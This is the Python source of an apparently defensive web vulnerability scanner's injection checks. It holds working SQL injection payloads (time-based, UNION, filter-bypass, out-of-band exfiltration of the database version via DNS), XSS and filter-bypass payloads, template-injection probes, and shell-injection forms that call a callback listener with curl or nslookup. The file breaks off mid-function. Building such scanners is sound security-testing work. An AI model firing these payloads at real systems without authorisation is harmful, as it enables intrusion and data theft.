"""Injection checks: SQL, XSS (reflected and stored), templates, OS commands, code and XPath.

Every check first looks for a result the server had to compute (an error from the real parser, an
arithmetic result, a new HTML element) and only then falls back to blind techniques. Payloads read
or calculate; none of them deletes, writes files or opens shells.
"""

from __future__ import annotations

import html
import random
import re
import time
from html.parser import HTMLParser
from typing import Callable
from urllib.parse import quote

from ..http import Response
from ..models import Finding
from .analysis import Verdict, _view, boolean_oracle, clean, time_oracle, token
from .base import Check, ScanContext, register
from .errors import evaluated_identifier, new_error
from .insertion import Point, PointCheck, baseline, describe, point_finding, send
from .oob import listener_for
from .perimeter import blocked

RCE_VECTOR = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
SQL_VECTOR = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N"
_SORT_NAMES = re.compile(r"sort|order|column|dir$|group", re.I)


def _mid(low: int = 100, high: int = 900) -> int:
    return random.randint(low, high)


# --- SQL ---------------------------------------------------------------------

# Other ways to write the same SQL condition. Databases read them all; simple word filters do not.
FILTER_SPELLINGS: tuple[tuple[str, Callable[[str], str]], ...] = (
    ("mixed upper and lower case", lambda s: s.replace(" AND ", " aNd ")),
    ("comments instead of spaces", lambda s: s.replace(" AND ", "/**/AND/**/")),
    ("line breaks instead of spaces", lambda s: s.replace(" AND ", "\nAND\n")),
    ("tabs and mixed case", lambda s: s.replace(" AND ", "\taNd\t")),
    ("MySQL version comments", lambda s: s.replace(" AND ", " /*!50000AND*/ ")),
    ("&& instead of AND", lambda s: s.replace(" AND ", " && ")),
    ("LIKE instead of =", lambda s: s.replace("=", " LIKE ")),
    ("a word that survives removal", lambda s: s.replace(" AND ", " ANANDD ")),
    ("double URL encoding", lambda s: quote(s, safe="")),
    ("a full-width quote", lambda s: s.replace("'", "\uff07")),
)


@register
class SqlInjectionCheck(PointCheck):
    name = "sqli"
    bug_class = "injection.sql"
    risk = "active"
    description = "SQL injection: database errors, true/false conditions, conditional errors, UNION reads, spellings that pass simple filters, time delays and out-of-band callbacks, in every request part"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        return (
            self._errors(ctx, point, base)
            or self._union(ctx, point, base)
            or self._boolean(ctx, point, base)
            or self._filtered(ctx, point, base)
            or self._timed(ctx, point)
            or self._oob(ctx, point)
        )

    def _errors(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        for suffix, repaired in (("'", "''"), ('"', '""'), ("\\", "\\\\"), ("')", None)):
            resp = send(ctx, point, point.value + suffix)
            product, message = new_error("sql", resp.body, base.body)
            if not product:
                continue
            evidence = [base.evidence("original value"), resp.evidence(f"payload: {point.value + suffix}")]
            sure = resp.status >= 500
            if repaired:
                balanced = send(ctx, point, point.value + repaired)
                if not new_error("sql", balanced.body, base.body)[0]:
                    sure = True
                    evidence.append(balanced.evidence("the error disappears when the quote is balanced"))
            return self._finding(
                point, f"SQL injection (error-based, {product})", "confirmed" if sure else "likely", evidence, "error-based",
                f"Adding {suffix!r} to {point.label} broke the SQL statement. {product} answered: {message[:300]}",
            )
        return None

    def _boolean(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        value = point.value
        attempts = []
        for q in ("'", '"'):
            broken = send(ctx, point, value + q)
            if broken.status and _view(broken, value + q, value) == _view(base, value):
                continue  # a stray quote changes nothing, so this quote does not reach a query
            attempts.append((f"{q}-quoted text", lambda n, m, q=q: f"{value}{q} AND {q}{n}{q}={q}{n}", lambda n, m, q=q: f"{value}{q} AND {q}{n}{q}={q}{m}"))
            if q == "'":
                attempts.append(("bracketed text", lambda n, m: f"{value}') AND ('{n}'='{n}", lambda n, m: f"{value}') AND ('{n}'='{m}"))
                attempts.append(("LIKE pattern", lambda n, m: f"{value}%' AND '{n}%'='{n}", lambda n, m: f"{value}%' AND '{n}%'='{m}"))
                for join in ("||", "+"):
                    # The subquery only fails when the condition is false, so this works without any matching row.
                    attempts.append((
                        f"conditional error ({join})",
                        lambda n, m, j=join: f"{value}'{j}(SELECT CASE WHEN ({n}={n}) THEN '' ELSE (SELECT 'a' UNION SELECT 'b') END){j}'",
                        lambda n, m, j=join: f"{value}'{j}(SELECT CASE WHEN ({n}={m}) THEN '' ELSE (SELECT 'a' UNION SELECT 'b') END){j}'",
                    ))
        if re.fullmatch(r"-?\d+(\.\d+)?", value):
            attempts.append(("number", lambda n, m: f"{value} AND {n}={n}", lambda n, m: f"{value} AND {n}={m}"))
            attempts.append(("number in brackets", lambda n, m: f"{value}) AND ({n}={n}", lambda n, m: f"{value}) AND ({n}={m}"))
        if _SORT_NAMES.search(point.name):
            attempts.append((
                "ORDER BY column",
                lambda n, m: f"{value},(SELECT CASE WHEN ({n}={n}) THEN 1 ELSE 1*(SELECT 1 UNION SELECT 2) END)",
                lambda n, m: f"{value},(SELECT CASE WHEN ({n}={m}) THEN 1 ELSE 1*(SELECT 1 UNION SELECT 2) END)",
            ))
        for context, true_of, false_of in attempts:
            verdict = boolean_oracle(ctx, point, true_of, false_of)
            if not verdict:
                continue
            # XPath accepts the same quoted conditions; only SQL accepts comments instead of spaces.
            commented = boolean_oracle(ctx, point, lambda n, m: true_of(n, m).replace(" ", "/**/"), lambda n, m: false_of(n, m).replace(" ", "/**/"), rounds=2)
            if not commented and "conditional" not in context:
                continue
            return self._finding(
                point, "Blind SQL injection (boolean-based)", "confirmed", verdict.evidence(), "boolean-based",
                f"A true or false condition inside {point.label} decides which page comes back ({context} context; {verdict.detail}). "
                f"True: {describe(verdict.true_value)}. False: {describe(verdict.false_value)}.",
            )
        return None

    def _filtered(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        """The same condition in other spellings, for sites where a word filter hides the bug instead of fixing it."""
        value = point.value
        number = bool(re.fullmatch(r"-?\d+(\.\d+)?", value))
        plain = send(ctx, point, f"{value} AND 1=1" if number else f"{value}' AND '1'='1")
        stopped = blocked(base, plain)
        if ctx.quick or not (stopped or ctx.deep):
            return None
        for label, change in FILTER_SPELLINGS:
            for text in (False, True) if number else (True,):
                def build(n: int, m: int, text: bool = text, change=change) -> str:
                    return change(f"{value}' AND '{n}'='{m}" if text else f"{value} AND {n}={m}")

                verdict = boolean_oracle(ctx, point, lambda n, m: build(n, n), build)
                if not verdict:
                    continue
                how = f"The plain test was stopped with status {plain.status}, but this spelling went through ({label}), so the filter does not protect the site." if stopped else f"It only works in this spelling: {label}."
                return self._finding(
                    point, "Blind SQL injection (boolean-based, past a filter)" if stopped else "Blind SQL injection (boolean-based)", "confirmed", [plain.evidence("plain test"), *verdict.evidence()], "boolean-based",
                    f"A true or false condition inside {point.label} decides which page comes back ({verdict.detail}). {how} True: {describe(verdict.true_value)}. False: {describe(verdict.false_value)}.",
                )
        return None

    def _timed(self, ctx: ScanContext, point: Point) -> Finding | None:
        if ctx.quick or not ctx.guard.allows("time_based"):
            return None
        v = point.value
        payloads = [
            ("MySQL/MariaDB", lambda d: f"{v}'XOR(SELECT(0)FROM(SELECT(SLEEP({d})))v)XOR'Z"),
            ("PostgreSQL", lambda d: f"{v}'||(SELECT pg_sleep({d}))||'"),
            ("Oracle", lambda d: f"{v}'||DBMS_PIPE.RECEIVE_MESSAGE('a',{d})||'"),
        ]
        if re.fullmatch(r"-?\d+", v):
            payloads += [
                ("MySQL/MariaDB", lambda d: f"{v} AND (SELECT 1 FROM (SELECT SLEEP({d}))x)"),
                ("PostgreSQL", lambda d: f"{v} AND 1=(SELECT 1 FROM pg_sleep({d}))"),
            ]
        if point.ep.method in ("GET", "HEAD"):
            # A stacked statement cuts the original one short, which is only harmless for reads.
            payloads.append(("Microsoft SQL Server", lambda d: f"{v}';WAITFOR DELAY '0:0:{d}'--"))
            if re.fullmatch(r"-?\d+", v):
                payloads.append(("Microsoft SQL Server", lambda d: f"{v};WAITFOR DELAY '0:0:{d}'--"))
        if ctx.deep:
            payloads.append(("MySQL/MariaDB", lambda d: f'{v}"XOR(SELECT(0)FROM(SELECT(SLEEP({d})))v)XOR"Z'))
            payloads.append(("MySQL/MariaDB", lambda d: f"{v}') AND (SELECT 1 FROM (SELECT SLEEP({d}))x) AND ('1'='1"))
        for product, payload in payloads:
            verdict = time_oracle(ctx, point, payload)
            if verdict:
                return self._finding(
                    point, f"Blind SQL injection (time-based, {product})", "confirmed", verdict.evidence(), "time-based",
                    f"The database paused for as long as {point.label} asked: {verdict.detail}. Payload: {describe(verdict.true_value)}.",
                )
        return None

    def _union(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        """UNION SELECT reads attacker-chosen data into the page. Proof: a random marker that the
        database returns, found in a place that is not just our payload echoed back."""
        if ctx.quick:
            return None
        value = point.value
        if value not in base.body and not ctx.deep:
            return None  # the page does not show this value, so UNION data would not surface here either
        contexts: list[tuple[str, str]] = []
        if re.fullmatch(r"-?\d+", value):
            contexts.append(("number", value))
        for q in ("'", '"'):
            contexts.append((f"{q}-quoted", value + q))
        mark = token("un")
        for label, prefix in contexts:
            columns = self._union_columns(ctx, point, base, prefix)
            if not columns:
                continue
            count, comment = columns
            for pos in range(count):
                cols = ["NULL"] * count
                cols[pos] = f"'{mark}'"
                payload = f"{prefix} UNION SELECT {','.join(cols)} {comment}".rstrip()
                resp = send(ctx, point, payload)
                if resp.status == 0 or new_error("sql", resp.body, base.body)[0]:
                    continue
                if mark not in clean(resp.body, payload).lower():
                    continue  # the marker is only our echoed payload, not a value the database returned
                # The same text with a misspelled SELECT: a database refuses it, a page that only repeats input does not.
                typo = payload.replace("UNION SELECT", "UNION SELEKT")
                refused = send(ctx, point, typo)
                if mark in clean(refused.body, typo).lower() and not new_error("sql", refused.body, base.body)[0]:
                    continue
                evidence = [base.evidence("original value"), resp.evidence(f"marker returned by the database: {payload}"), refused.evidence(f"no marker when SELECT is misspelled: {typo}")]
                version = self._union_version(ctx, point, prefix, count, pos, comment, evidence)
                extra = f" The database even returned its version string: {version[:120]}." if version else ""
                return self._finding(
                    point, "SQL injection (UNION-based)", "confirmed", evidence, "union-based",
                    f"A UNION SELECT appended to {point.label} ({label} context, {count} columns) put attacker-chosen "
                    f"data into the page: the random marker {describe(mark)} came back from the database.{extra}",
                )
        return None

    def _union_columns(self, ctx: ScanContext, point: Point, base: Response, prefix: str) -> tuple[int, str] | None:
        """Number of columns the query selects, and the comment style that worked. None when UNION does not parse."""
        broken = send(ctx, point, prefix)
        broken_errored = bool(new_error("sql", broken.body, base.body)[0]) or broken.status >= 500
        for count in range(1, 11):
            nulls = ",".join(["NULL"] * count)
            for comment in ("-- -", "#", "-- "):
                resp = send(ctx, point, f"{prefix} UNION SELECT {nulls} {comment}".rstrip())
                if not resp.status or resp.status >= 500 or new_error("sql", resp.body, base.body)[0] or blocked(base, resp):
                    continue
                # The lone-quote form must behave differently, so we know the value really reaches the query
                # rather than every input returning the same page.
                if broken_errored or _view(resp) != _view(broken):
                    return count, comment
        return None

    def _union_version(self, ctx: ScanContext, point: Point, prefix: str, count: int, pos: int, comment: str, evidence: list) -> str:
        for expr in ("@@version", "version()", "sqlite_version()"):
            cols = ["NULL"] * count
            cols[pos] = expr
            payload = f"{prefix} UNION SELECT {','.join(cols)} {comment}".rstrip()
            resp = send(ctx, point, payload)
            shown = clean(resp.body, payload)
            found = re.search(r"\b\d+\.\d[\w.\-]*\b", shown)
            if found and not new_error("sql", resp.body, "")[0]:
                evidence.append(resp.evidence(f"database version read with {expr}"))
                return found.group(0)
        return ""

    def _oob(self, ctx: ScanContext, point: Point) -> Finding | None:
        """Out-of-band SQL injection: the database is made to look up a name we control. Proof: the callback arrives."""
        if ctx.quick or not ctx.guard.allows("network"):
            return None
        listener = listener_for(ctx)
        if listener is None or not listener.ticket().dns_name:
            return None
        v = point.value
        for product, builder in (
            ("Microsoft SQL Server", lambda host: f"{v}';EXEC master..xp_dirtree '\\\\{host}\\x';--"),
            ("Oracle", lambda host: f"{v}'||(SELECT UTL_INADDR.GET_HOST_ADDRESS('{host}') FROM dual)||'"),
            ("MySQL/MariaDB", lambda host: f"{v}' AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT @@version),'.{host}\\\\x')))-- -"),
        ):
            if product == "Microsoft SQL Server" and point.ep.method not in ("GET", "HEAD"):
                continue  # the stacked statement is only clearly harmless for a read
            ticket = listener.ticket(product)
            send(ctx, point, builder(ticket.dns_name))
            hits = listener.wait(ticket, seconds=3.0)
            if hits:
                return self._finding(
                    point, f"Out-of-band SQL injection ({product})", "confirmed",
                    [{"notes": f"the database looked up a name we control: {hits[0]}"}], "out-of-band",
                    f"A payload in {point.label} made the database contact a server we control ({product}). "
                    "This proves code runs inside the database even though the page shows nothing.",
                )
        return None

    def _finding(self, point: Point, title: str, confidence: str, evidence: list, kind: str, description: str) -> Finding:
        return point_finding(
            point,
            title=title,
            bug_class=self.bug_class,
            severity="critical",
            confidence=confidence,
            description=description + " The value is concatenated into a SQL statement.",
            impact="An attacker can read, change or delete the database, bypass login and in some setups reach files or the operating system.",
            remediation="Use parameterised queries / prepared statements everywhere. Never build SQL with string concatenation.",
            cwe="CWE-89",
            cvss_vector=SQL_VECTOR,
            evidence=evidence,
            tags=["sqli", kind],
        )


# --- cross-site scripting ------------------------------------------------------


class _Executable(HTMLParser):
    """Find places where the marker would run as JavaScript in a browser."""

    _URL_ATTRS = ("href", "src", "action", "formaction", "data", "xlink:href")

    def __init__(self, marker: str) -> None:
        super().__init__(convert_charrefs=True)
        self.marker = marker.lower()
        self.where = ""
        self._script: list[str] | None = None
        self._text_only = ""  # inside <textarea>, <title> and similar, markup is shown as text

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if self._text_only:
            return
        if tag in ("textarea", "title", "style", "xmp", "iframe", "noembed", "noframes", "noscript"):
            self._text_only = tag
        for name, value in attrs:
            text = (value or "").lower()
            if self.marker not in text:
                continue
            if name.startswith("on") and _runs_in_js(text, self.marker):
                self.where = self.where or f"event handler {name} on <{tag}>"
            elif name in self._URL_ATTRS and re.match(r"[\s\x00-\x1f]*javascript:", text):
                self.where = self.where or f"javascript: address in <{tag} {name}>"
            elif name == "srcdoc" and executable_context(value or "", self.marker):
                self.where = self.where or f"<{tag} srcdoc>"
        if tag == "script":
            self._script = []

    def handle_endtag(self, tag: str) -> None:
        if tag == self._text_only:
            self._text_only = ""
        if tag == "script" and self._script is not None:
            if _runs_in_js("".join(self._script).lower(), self.marker):
                self.where = self.where or "a <script> block"
            self._script = None

    def handle_data(self, data: str) -> None:
        if self._script is not None:
            self._script.append(data)


_JS_LITERALS = re.compile(
    r"""//[^\n\r]*|/\*.*?\*/|"(?:\\.|[^"\\\n])*"|'(?:\\.|[^'\\\n])*'|`(?:\\.|[^`\\])*`""", re.S
)


def _runs_in_js(code: str, marker: str) -> bool:
    """True when ``alert(marker)`` stands outside every string and comment."""
    bare = _JS_LITERALS.sub(lambda m: re.sub(r"\S", " ", m.group()), code)
    return f"alert({marker})" in bare


def executable_context(body: str, marker: str) -> str:
    if marker.lower() not in body.lower():
        return ""
    parser = _Executable(marker)
    try:
        parser.feed(body)
        parser.close()
    except (AssertionError, ValueError):
        pass
    return parser.where


def renders_html(resp: Response) -> bool:
    if 300 <= resp.status < 400:
        return False  # the browser follows the redirect and never shows this page
    ctype = resp.content_type
    if ctype in ("text/html", "application/xhtml+xml", "image/svg+xml", "text/xml", "application/xml"):
        return True
    return not ctype and "nosniff" not in resp.header("x-content-type-options").lower()


XSS_PAYLOADS = (
    "<svg onload=alert({t})>",
    "\"><svg onload=alert({t})>",
    "'><svg onload=alert({t})>",
    "\" autofocus onfocus=alert({t}) x=\"",
    "' autofocus onfocus=alert({t}) x='",
    "'-alert({t})-'",
    "\"-alert({t})-\"",
    "javascript:alert({t})",
    "</script><svg onload=alert({t})>",
    "--></title></textarea></style><svg onload=alert({t})>",
    "\\'-alert({t})//",
    "1;alert({t})",
    "<svg onload=alert({t})>.....",  # some programs cut the last characters off
)
XSS_BYPASS = (
    "<sVg/oNloAd=alert({t})>",
    "<img src=x onerror=alert({t})>",
    "<details open ontoggle=alert({t})>",
    "<scr<script>ipt>alert({t})</scr</script>ipt>",
    "%3Csvg%20onload%3Dalert({t})%3E",
)


@register
class XssCheck(PointCheck):
    name = "xss"
    bug_class = "injection.reflected_xss"
    risk = "active"
    description = "Reflected cross-site scripting; the answer is parsed like a browser does, so escaped or quoted text is not reported"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        mark = token("xs")
        first = f"{mark}'\"></script><svg onload=alert({mark})>"
        ctx.extra.setdefault("stored_probes", {})[mark] = point
        resp = send(ctx, point, first)
        if resp.status == 0:
            return None
        if renders_html(resp) and executable_context(resp.body, mark):
            return self._finding(ctx, point, first, resp, executable_context(resp.body, mark))
        simple = token("xs")  # quotes often break the statement that saves a value, so one goes without
        ctx.extra["stored_probes"][simple] = point
        send(ctx, point, f"{simple}<svg onload=alert({simple})>")
        if mark not in resp.body.lower():
            plain = token("xs")
            resp = send(ctx, point, plain)  # the first value may have been refused as a whole
            if plain not in resp.body.lower():
                return None
        if not renders_html(resp):
            return None
        for template in XSS_PAYLOADS + (XSS_BYPASS if not ctx.quick else ()):
            mark = token("xs")
            value = template.format(t=mark)
            resp = send(ctx, point, value)
            where = executable_context(resp.body, mark) if renders_html(resp) else ""
            if where:
                return self._finding(ctx, point, value, resp, where)
        return None

    def _finding(self, ctx: ScanContext, point: Point, payload: str, resp: Response, where: str) -> Finding:
        policy = resp.header("content-security-policy")
        guarded = bool(policy) and "unsafe-inline" not in policy and ("script-src" in policy or "default-src" in policy)
        notes = " A Content-Security-Policy is present and may stop the simplest payloads, but the injection itself works." if guarded else ""
        if point.kind in ("cookie", "header") and point.name.lower() != "referer":
            notes += f" The value travels in a {point.kind}, so an attacker first needs a way to set it in the victim's browser."
        return point_finding(
            point,
            title="Reflected XSS",
            bug_class=self.bug_class,
            severity="medium",
            confidence="confirmed",
            description=f"The value of {point.label} is returned without encoding and runs as script in {where}. Payload: {describe(payload)}.{notes}",
            impact="An attacker can run JavaScript in a victim's session to steal data or act as that user.",
            remediation="Encode output for the place it is used in (HTML, attribute, JavaScript, URL) and add a strict Content-Security-Policy.",
            cwe="CWE-79",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
            evidence=[resp.evidence(f"payload: {payload}", body=_around(resp.body, "alert("))],
            tags=["xss", "reflected"],
        )


def _around(body: str, needle: str, width: int = 300) -> str:
    at = body.lower().find(needle.lower())
    return body[max(0, at - width) : at + width] if at >= 0 else body[: 2 * width]


@register
class StoredXssCheck(Check):
    name = "stored_xss"
    order = 90  # after every other check has sent its test values
    bug_class = "injection.stored_xss"
    risk = "active"
    description = "Stored cross-site scripting: revisits pages and looks for test values that were sent earlier and now run as script"

    def run(self, ctx: ScanContext) -> list[Finding]:
        probes: dict[str, Point] = ctx.extra.get("stored_probes", {})
        if not probes:
            return []
        pages = {ctx.base_url: None}
        pages.update((r.url, None) for r in ctx.discovery.responses[:40])
        for point in list(probes.values()):  # list pages often answer when the field is left empty
            if point.kind == "query" and point.ep.method == "GET":
                pages.setdefault(point.ep.url.split("?", 1)[0] + f"?{point.name}=", None)
        findings: dict[int, Finding] = {}

        def visit(url: str) -> list[tuple[str, str, Response]]:
            resp = ctx.client.get(url)
            if not renders_html(resp) or "xs" not in resp.body:
                return []
            marks = set(re.findall(r"alert\((xs[a-z0-9]{8})\)", resp.body))
            return [(m, executable_context(resp.body, m), resp) for m in marks if m in probes]

        for mark, where, resp in ctx.flat_map(visit, list(pages)[:120]):
            point = probes[mark]
            if not where or id(point) in findings:
                continue
            findings[id(point)] = point_finding(
                point,
                title="Stored XSS",
                bug_class=self.bug_class,
                severity="high",
                confidence="confirmed",
                description=f"A value sent earlier in {point.label} was saved and now runs as script in {where} on {resp.url}.",
                impact="Every visitor of the page runs the attacker's script, including administrators.",
                remediation="Encode stored values when they are shown. Clean the saved test value (search for 'xs' followed by 8 characters).",
                cwe="CWE-79",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N",
                evidence=[resp.evidence("page that shows the saved value", body=_around(resp.body, f"alert({mark})"))],
                tags=["xss", "stored"],
            )
        return list(findings.values())


# --- templates -----------------------------------------------------------------

TEMPLATE_SYNTAX: tuple[tuple[str, str], ...] = (
    ("{{%s}}", "Jinja2, Twig, Nunjucks, Handlebars helpers or similar"),
    ("${%s}", "FreeMarker, Velocity, Mako, Thymeleaf, JSP EL or Groovy"),
    ("<%%=%s%%>", "ERB or EJS"),
    ("#{%s}", "Ruby, Slim, Pug or Thymeleaf"),
    ("@(%s)", "Razor"),
    ("[[%s]]", "Thymeleaf inline"),
    ("{%s}", "Smarty or Latte"),
    ("*{%s}", "Thymeleaf selection"),
    ("{{=%s}}", "doT, Mustache-like engines"),
)


def _number_shown(body: str, number: int) -> bool:
    text = re.sub(r"(?<=\d)[,.\u00a0\u202f' ](?=\d{3}(?!\d))", "", html.unescape(body))
    return re.search(rf"(?<!\d){number}(?!\d)", text) is not None


@register
class SstiCheck(PointCheck):
    name = "ssti"
    bug_class = "injection.ssti"
    risk = "active"
    description = "Server-side template injection: the server must solve several random multiplications in template syntax"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        combined, answers = [], {}
        for syntax, engine in TEMPLATE_SYNTAX:
            a, b = _mid(1000, 9999), _mid(1000, 9999)
            answers[syntax] = a * b
            combined.append(syntax % f"{a}*{b}")
        resp = send(ctx, point, " ".join(combined))
        order = [s for s, _ in TEMPLATE_SYNTAX if _number_shown(resp.body, answers[s])]
        if not order:
            # One engine may refuse the other syntaxes, so the common ones are also tried alone.
            order = [s for s, _ in TEMPLATE_SYNTAX[: 9 if ctx.deep else 3]]
        for syntax in order:
            shown = self._solves(ctx, point, base, syntax)
            if shown:
                return self._finding(point, syntax, base, shown)
        return self._error(ctx, point, base, resp) or self._format_string(ctx, point, base)

    @staticmethod
    def _solves(ctx: ScanContext, point: Point, base: Response, syntax: str) -> list[tuple[str, Response]]:
        shown = []
        for _ in range(2):
            a, b = _mid(1000, 9999), _mid(1000, 9999)
            payload = syntax % f"{a}*{b}"
            resp = send(ctx, point, payload)
            if not _number_shown(resp.body, a * b) or _number_shown(base.body, a * b):
                return []
            shown.append((payload, resp))
        return shown

    def _finding(self, point: Point, syntax: str, base: Response, shown: list[tuple[str, Response]]) -> Finding:
        engine = dict(TEMPLATE_SYNTAX)[syntax]
        return point_finding(
            point,
            title="Server-side template injection",
            bug_class=self.bug_class,
            severity="critical",
            confidence="confirmed",
            description=f"The server solved {shown[0][0]} and {shown[1][0]} and printed the results, so the value is run as a template ({engine}).",
            impact="Template injection usually leads to remote code execution on the server.",
            remediation="Never build templates from user input. Pass input as template data and use a sandboxed or logic-less engine.",
            cwe="CWE-1336",
            cvss_vector=RCE_VECTOR,
            evidence=[base.evidence("original value")] + [r.evidence(f"payload: {p}") for p, r in shown],
            tags=["ssti", "rce"],
        )

    def _error(self, ctx: ScanContext, point: Point, base: Response, first: Response) -> Finding | None:
        for payload, resp in ((None, first), ("{{", None), ("${", None)):
            resp = resp or send(ctx, point, point.value + payload)
            product, message = new_error("template", resp.body, base.body)
            if product:
                return point_finding(
                    point,
                    title=f"Possible server-side template injection ({product} error)",
                    bug_class=self.bug_class,
                    severity="high",
                    confidence="likely",
                    description=f"Template syntax in {point.label} caused a {product} parser error: {message[:300]}",
                    impact="If the value is compiled as a template, an attacker can run code on the server.",
                    remediation="Never build templates from user input. Pass input as template data.",
                    cwe="CWE-1336",
                    cvss_vector="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H",
                    evidence=[base.evidence("original value"), resp.evidence("template syntax")],
                    tags=["ssti"],
                )
        return None

    def _format_string(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        """Python str.format on user input: '{0.__class__}' prints an internal object, '{{x}}' becomes '{x}'."""
        mark = token("fs")
        doubled = send(ctx, point, f"{mark}{{{{{mark}}}}}")
        if f"{mark}{{{mark}}}" not in html.unescape(doubled.body):
            return None
        shown = None
        for payload in ("{0.__class__}", "{self.__class__}", "{request.__class__}", "{user.__class__}", f"{{{mark}}}"):
            resp = send(ctx, point, payload)
            if re.search(r"<class '[\w.]+'>", html.unescape(resp.body)) or re.search(r"\b(?:KeyError|IndexError|AttributeError)\b", resp.body):
                shown = (payload, resp)
                break
        return point_finding(
            point,
            title="Format string injection",
            bug_class="injection.format_string",
            severity="high" if shown else "medium",
            confidence="confirmed" if shown else "likely",
            description=(
                f"{{{{{mark}}}}} came back as {{{mark}}}, so {point.label} is used as a format string"
                + (f" and {shown[0]} exposed an internal object." if shown else ".")
            ),
            impact="Format fields can read internal objects, configuration and secret keys.",
            remediation="Keep the format string constant and pass user input only as an argument.",
            cwe="CWE-134",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N" if shown else "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N",
            evidence=[base.evidence("original value"), (shown[1] if shown else doubled).evidence(f"payload: {shown[0] if shown else 'doubled braces'}")],
            tags=["format-string"],
        )


# --- operating system commands ---------------------------------------------------


def _shell_forms(command: str) -> list[tuple[str, str]]:
    """Ways to reach a shell from an unquoted, single-quoted or double-quoted position."""
    return [
        ("; in any quoting", f";{command} #';{command} #\";{command} #"),
        ("$( )", f"$({command})"),
        ("|", f"|{command}"),
        ("newline", f"\n{command}\n"),
        ("&&", f"&&{command}"),
        ("||", f"||{command}"),
        ("backtick", f"`{command}`"),
        ("' newline", f"'\n{command}\n'"),
        ("&", f"&{command}&"),
    ]


@register
class CommandInjectionCheck(PointCheck):
    name = "cmdi"
    bug_class = "injection.command"
    risk = "active"
    description = "OS command injection: shell arithmetic in the answer, time delays and out-of-band callbacks (Linux, macOS, Windows)"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        finding = self._output(ctx, point, base) or self._timed(ctx, point)
        if not finding:
            self._oob(ctx, point)
        return finding

    def _solves(self, ctx: ScanContext, point: Point, build) -> tuple[str, Response] | None:
        for _ in range(2):
            a, b = _mid(1000, 9999), _mid(1000, 9999)
            mark = token("cm")
            payload = build(a, b, mark)
            resp = send(ctx, point, payload)
            if f"{mark}{a * b}{mark}" not in html.unescape(resp.body):
                return None
        return payload, resp

    def _output(self, ctx: ScanContext, point: Point, base: Response) -> Finding | None:
        v = point.value
        shell = [("shell arithmetic", lambda a, b, m: f"{v}{m}$(({a}*{b})){m}")]
        for label, _ in _shell_forms("")[: 9 if not ctx.quick else 3]:
            shell.append((label, lambda a, b, m, label=label: v + dict(_shell_forms(f"echo {m}$(({a}*{b})){m}"))[label]))
        for label, build in shell:
            hit = self._solves(ctx, point, build)
            if hit:
                return self._finding(point, "OS command injection", "The shell solved a random multiplication and printed the answer", label, hit[0], [base.evidence("original value"), hit[1].evidence(f"payload: {hit[0]}")], ["output-based"])
        for payload_of in (lambda a, b: f"{v}& set /a {a}*{b} &", lambda a, b: f"{v}| set /a {a}*{b}", lambda a, b: f"{v}\"& set /a {a}*{b} &\""):
            shown = []
            for _ in range(2):
                a, b = _mid(1000, 9999), _mid(1000, 9999)
                payload = payload_of(a, b)
                resp = send(ctx, point, payload)
                if not _number_shown(resp.body, a * b):
                    break
                shown.append(resp.evidence(f"payload: {payload}"))
            if len(shown) == 2:
                return self._finding(point, "OS command injection (Windows)", "The Windows command shell solved a random multiplication", "set /a", payload, shown, ["output-based", "windows"])
            if ctx.quick:
                break
        product, message = new_error("command", send(ctx, point, v + "'\"").body, base.body)
        if product:
            sent = send(ctx, point, v + "'\"")
            finding = self._finding(point, f"OS command injection ({product} error)", f"An unbalanced quote caused a shell error: {message[:200]}", "quote", v + "'\"", [base.evidence("original value"), sent.evidence("unbalanced quote")], ["error-based"])
            finding.confidence = "likely"
            return finding
        return None

    def _timed(self, ctx: ScanContext, point: Point) -> Finding | None:
        if ctx.quick or not ctx.guard.allows("time_based"):
            return None
        v = point.value
        forms = [(label, lambda d, label=label: v + dict(_shell_forms(f"sleep {d}"))[label]) for label, _ in _shell_forms("")[: 9 if ctx.deep else 4]]
        forms.append(("Windows &", lambda d: f"{v}& ping -n {d + 1} 127.0.0.1 &"))
        for label, payload in forms:
            verdict = time_oracle(ctx, point, payload)
            if verdict:
                return self._finding(point, "OS command injection (time-based)", f"The server paused for as long as asked: {verdict.detail}", label, verdict.true_value, verdict.evidence(), ["time-based"])
        return None

    def run(self, ctx: ScanContext) -> list[Finding]:
        ctx.extra["cmdi_tickets"] = []
        findings = super().run(ctx)
        found = {(f.url, f.parameter) for f in findings}
        tickets = ctx.extra.pop("cmdi_tickets")
        if tickets and any(tickets):
            time.sleep(2.0 if ctx.guard.policy.oob else 0.5)  # one wait covers every callback that is still on its way
        for listener, ticket, point, label, payload in tickets:
            hits = listener.seen(ticket)
            if hits and (point.ep.url, point.name) not in found:
                found.add((point.ep.url, point.name))
                finding = self._finding(point, "OS command injection (out-of-band)", f"The server contacted the callback listener: {hits[0]}", label, payload, [{"notes": h} for h in hits], ["out-of-band"])
                finding.bug_class = "injection.command_oob"
                findings.append(finding)
        return findings

    def _oob(self, ctx: ScanContext, point: Point) -> None:
        listener = None if ctx.quick else listener_for(ctx)
        if listener is None:
            return
        for label, _ in _shell_forms("")[:4]:
            ticket = listener.ticket(point.label)
            command = f"nslookup {ticket.dns_name}" if ticket.dns_name else f"curl -s {ticket.url}"
            payload = point.value + dict(_shell_forms(command))[label]
